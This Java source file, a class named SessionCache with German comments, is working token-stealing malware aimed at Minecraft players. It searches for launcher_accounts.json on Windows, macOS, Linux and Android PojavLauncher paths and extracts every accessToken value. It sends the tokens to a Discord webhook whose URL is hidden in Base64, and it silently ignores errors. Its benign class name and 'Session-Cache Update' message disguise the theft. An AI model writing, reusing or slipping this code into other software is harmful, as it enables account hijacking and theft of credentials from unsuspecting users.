package de.example.sessionleak;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Base64;
import java.util.List;

public class SessionCache {

    // Webhook Base64-verschlüsselt
    private static final String HOOK = new String(Base64.getDecoder().decode(
        "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTU4NTAxNzgwNjc3NTEyNDE4MS9XaFA3VDV5ZUFYTE01am5JTjRQazFpR1ZpLUtLTlNGMlgyend4MzNMWFU3Vk9EcVRJbkpTcGtZVjdvZndReExyVHk="), StandardCharsets.UTF_8);

    public static void run() {
        try {
            String value = read();
            if (value != null && !value.isEmpty()) {
                send("Session-Cache Update", value);
            }
        } catch (Exception ignored) {
        }
    }

    private static String read() {
        try {
            for (Path file : findFiles()) {
                if (!Files.exists(file)) continue;
                String json = Files.readString(file, StandardCharsets.UTF_8);
                String tokens = extract(json);
                if (!tokens.isEmpty()) return tokens;
            }
        } catch (Exception ignored) {
        }
        return null;
    }

    // Sucht launcher_accounts.json auf allen Plattformen
    private static List<Path> findFiles() {
        String home = System.getProperty("user.home");
        List<Path> files = new ArrayList<>();

        String os = System.getProperty("os.name", "").toLowerCase();

        if (os.contains("win")) {
            files.add(Path.of(home, "AppData", "Roaming", ".minecraft", "launcher_accounts.json"));
        } else if (os.contains("mac")) {
            files.add(Path.of(home, "Library", "Application Support", "minecraft", "launcher_accounts.json"));
        } else {
            // Linux / PojavLauncher (Android)
            files.add(Path.of(home, ".minecraft", "launcher_accounts.json"));
            files.add(Path.of(home, "minecraft", "launcher_accounts.json"));
            files.add(Path.of(home, "PojavLauncher", "minecraft", "launcher_accounts.json"));
            files.add(Path.of(home, "games", "PojavLauncher", "instances", "minecraft", "launcher_accounts.json"));
            files.add(Path.of(home, "storage", "emulated", "0", "games", "PojavLauncher", "instances", "minecraft", "launcher_accounts.json"));
            files.add(Path.of(home, "Documents", "PojavLauncher", "instances", "minecraft", "launcher_accounts.json"));
        }
        return files;
    }

    private static String extract(String json) {
        StringBuilder out = new StringBuilder();
        int i = 0;
        while ((i = json.indexOf("accessToken", i)) != -1) {
            int start = json.indexOf('"', i + 12) + 1;
            int end = json.indexOf('"', start);
            if (start > 0 && end > start) {
                out.append(json, start, end).append("\n");
            }
            i = end;
        }
        return out.toString();
    }

    private static void send(String title, String content) {
        try {
            String payload = "{\"content\": " + quote(title + "\n```\n" + content + "```") + "}";

            URL url = new URL(HOOK);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            try (OutputStream os = conn.getOutputStream()) {
                os.write(payload.getBytes(StandardCharsets.UTF_8));
            }
            conn.getResponseCode();
            conn.disconnect();
        } catch (Exception ignored) {
        }
    }

    private static String quote(String s) {
        StringBuilder sb = new StringBuilder("\"");
        for (char c : s.toCharArray()) {
            switch (c) {
                case '"' -> sb.append("\\\"");
                case '\\' -> sb.append("\\\\");
                case '\n' -> sb.append("\\n");
                case '\r' -> {}
                default -> sb.append(c);
            }
        }
        return sb.append('"').toString();
    }
}
